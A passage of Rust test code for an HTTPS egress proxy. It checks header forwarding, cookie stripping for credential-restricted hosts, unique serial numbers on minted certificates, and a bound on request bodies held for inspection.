        let arrived = world.arrived().pop().expect("arrived");
        let got = |name: &str| arrived.headers.get(name).map(|value| value.to_str().expect("text"));
        assert_eq!(got("content-length"), length, "{head:?}");
        assert_eq!(got("transfer-encoding"), chunked.then_some("chunked"), "{head:?}");
        assert_eq!(arrived.body, arrives, "{head:?}");
    }
}

/// A client with a cookie store sends back what it gets, and would be refused where only our credentials may go.
#[tokio::test]
async fn keeps_cookies_away_where_they_are_refused() {
    let world = World::new(Setup::default()).await;
    for (host, path, kept) in [
        ("github.com", "/o/r/releases/download/v1/a", false),
        ("registry.npmjs.org", "/react", false),
        ("api.example.com", "/", true),
    ] {
        let (line, header) = (format!("GET {path}"), format!("Host: {host}"));
        let response = world.https(host, &request(&[&line, &header], "")).await;
        assert_eq!(status(&response), "200", "{response}");
        assert_eq!(response.contains("set-cookie: a=b"), kept, "{host}: {response}");
    }
}

#[tokio::test]
async fn every_certificate_has_its_own_serial_number() {
    let world = World::new(Setup::default()).await;
    let mut serials = Vec::new();
    for host in ["github.com", "registry.npmjs.org"] {
        let stream = world.tls(world.tcp().await, host).await.expect("TLS");
        let certificate = stream.get_ref().1.peer_certificates().expect("certificates")[0].to_vec();
        // SEQUENCE, SEQUENCE, [0] version, INTEGER serial number.
        let version = certificate
            .windows(5)
            .position(|bytes| bytes == [0xa0, 3, 2, 1, 2])
            .expect("version");
        let [0x02, length, serial @ ..] = &certificate[version + 5..] else {
            panic!("no serial number")
        };
        serials.push(serial[..usize::from(*length)].to_vec());
    }
    assert!(serials.iter().all(|serial| serial.len() > 8 && serial.len() <= 20));
    assert_ne!(serials[0], serials[1]);
}

/// Bodies the proxy has read wait for a destination that takes nothing. There are never more of them than allowed.
#[tokio::test]
async fn bounds_the_bodies_in_memory() {
    let silent = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let policy = Policy::from_toml(Setup::default().policy, Mode::Deny).expect("valid policy");
    let log = Output::default();
    let mut roots = RootCertStore::empty();
    roots.add(any_certificate()).expect("root");
    let mut proxy = Proxy::with_roots(
        Arc::new(policy),
        Arc::new(Log::new(log.clone(), u64::MAX)),
        secrets(),
        Some(roots),
    )
    .expect("proxy");
    let addr = silent.local_addr().expect("address");
    proxy.upstream.routes.insert(name("api.anthropic.com"), addr);
    let ca = CertificateDer::from_pem_slice(proxy.ca_pem().as_bytes()).expect("PEM");
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind");
    listener.set_nonblocking(true).expect("non-blocking");
    let addr = listener.local_addr().expect("address");
    let mut tasks = JoinSet::new();
    tasks.spawn(async move { proxy.serve(vec![listener]).await.expect("serve") });
    let world = Arc::new(World {
        proxy: addr,
        ca,
        arrived: Arc::default(),
        log,
        _tasks: tasks,
    });

    let mut guests = JoinSet::new();
    for _ in 0..MAX_INSPECTIONS + 4 {
        let world = Arc::clone(&world);
        guests.spawn(async move {
            let head = ["POST /v1/messages", "Host: api.anthropic.com"];
            world.https("api.anthropic.com", &request(&head, "{}")).await
        });
    }
    let mut waiting = Vec::new();
    while let Ok(accepted) = timeout(Duration::from_secs(1), silent.accept()).await {
        waiting.push(accepted.expect("accept"));
    }
    assert_eq!(waiting.len(), MAX_INSPECTIONS);
    // When these fail, the others get their turn.
    waiting.clear();
    timeout(Duration::from_secs(5), silent.accept())
        .await
        .expect("in time")
        .expect("accept");
}
